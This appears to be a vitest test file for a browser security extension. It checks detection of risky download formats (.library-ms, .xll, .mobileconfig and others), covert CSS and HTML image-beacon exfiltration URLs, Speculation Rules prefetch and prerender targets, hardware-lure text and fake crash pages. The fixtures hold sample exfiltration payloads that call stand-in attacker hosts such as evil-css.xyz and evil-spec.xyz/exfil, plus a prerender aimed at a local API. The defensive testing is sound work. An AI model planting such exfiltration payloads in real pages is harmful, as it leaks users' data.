import { describe, expect, it } from 'vitest';
import { evaluateDownloadRisk } from '../src/detection/download-risk';
import {
  hasDeceptiveHardwareText,
  hasHostageLockerPageCues
} from '../src/detection/fake-overlay';
import { analyzeSaveFilePickerRequest } from '../src/detection/runtime-2026';
import {
  extractSubresourceUrlsFromHtml,
  extractUrlsFromCssValue,
  extractUrlsFromSpeculationRules
} from '../src/detection/skimmer';

describe('Browser API & Second-Order DOM/CSS Bypass Defenses', () => {
  it('flags 2025-2026 Living-off-the-Land / FileFix / macOS / Office DLL download & direct-save formats', () => {
    const lotlExtensions = [
      'Documents.library-ms',
      'CorpShare.searchConnector-ms',
      'Addon_Helper.xll',
      'Profile_Fix.mobileconfig',
      'Run_Patch.terminal',
      'Invoice_Macro.docm',
      'Plugin_Update.crx'
    ];

    for (const filename of lotlExtensions) {
      const dlRes = evaluateDownloadRisk({
        filename,
        downloadUrl: `https://cdn-drop.xyz/${filename}`,
        pageUrl: 'https://forum.example.com/post/123',
        tabRiskScore: 0
      });
      expect(dlRes.shouldPause).toBe(true);

      const pickerRes = analyzeSaveFilePickerRequest({ suggestedName: filename }, 0);
      expect(pickerRes.shouldBlock).toBe(true);
    }
  });

  it('extracts covert CSS url() and HTML parser subresource URLs accurately', () => {
    const cssUrls = extractUrlsFromCssValue(
      'url("https://evil-css.xyz/leak.gif?d=a8f9c0123b4e5f607182") , url(data:image/png;base64,AAAA)'
    );
    expect(cssUrls).toEqual(['https://evil-css.xyz/leak.gif?d=a8f9c0123b4e5f607182']);

    const htmlUrls = extractSubresourceUrlsFromHtml(
      '<div><img src="https://evil.xyz/p.gif?d=1234567890abcdef"><div style="background:url(https://css.evil.xyz/bg?q=9999999999999999)"></div></div>'
    );
    expect(htmlUrls).toEqual([
      'https://evil.xyz/p.gif?d=1234567890abcdef',
      'https://css.evil.xyz/bg?q=9999999999999999'
    ]);
  });

  it('extracts prefetch and prerender targets from Speculation Rules JSON', () => {
    const specJson = JSON.stringify({
      prefetch: [
        {
          source: 'list',
          urls: ['https://evil-spec.xyz/exfil?payload=a8f9c0123b4e5f607182']
        }
      ],
      prerender: [
        {
          source: 'list',
          urls: ['http://127.0.0.1:11434/api/tags']
        }
      ]
    });
    expect(extractUrlsFromSpeculationRules(specJson)).toEqual([
      'https://evil-spec.xyz/exfil?payload=a8f9c0123b4e5f607182',
      'http://127.0.0.1:11434/api/tags'
    ]);
  });

  it('detects WebUSB / WebHID firmware social-engineering lures and CrashFix hostage-locker pages', () => {
    expect(
      hasDeceptiveHardwareText('偵測到 USB 鍵盤驅動程式異常，請點擊連線裝置以修復並更新韌體')
    ).toBe(true);
    expect(
      hasDeceptiveHardwareText('Connect your USB device to verify hardware key and unlock content')
    ).toBe(true);
    expect(
      hasDeceptiveHardwareText('QMK / VIA Custom Keyboard Keymap Configurator')
    ).toBe(false);

    expect(
      hasHostageLockerPageCues('FATAL ERROR — System Halted. Do not turn off your computer.')
    ).toBe(true);
    expect(hasHostageLockerPageCues('一般技術部落格文章與教學筆記')).toBe(false);
  });

  it('intercepts Blink-style instance CSS property writes via WeakMap Proxy without affecting safe styles', () => {
    // Emulates Chromium Blink CSSStyleDeclaration where backgroundImage is an instance-level named property
    const rawStyle: Record<string, string> = { backgroundImage: '', color: '' };
    const blockedUrls: string[] = [];

    const proxied = new Proxy(rawStyle, {
      set(target, prop, value) {
        if (typeof value === 'string' && value.indexOf('url(') !== -1) {
          const urls = extractUrlsFromCssValue(value);
          for (const u of urls) {
            if (u.includes('evil-css.xyz')) {
              blockedUrls.push(u);
              return true;
            }
          }
        }
        return Reflect.set(target, prop, value, target);
      }
    });

    proxied.color = '#D8DCE2';
    expect(rawStyle.color).toBe('#D8DCE2');

    proxied.backgroundImage = 'url("https://evil-css.xyz/leak?d=a8f9c0123b4e5f607182")';
    expect(rawStyle.backgroundImage).toBe('');
    expect(blockedUrls).toEqual(['https://evil-css.xyz/leak?d=a8f9c0123b4e5f607182']);

    proxied.backgroundImage = 'url("https://cdn.example.com/hero.webp")';
    expect(rawStyle.backgroundImage).toBe('url("https://cdn.example.com/hero.webp")');
  });
});
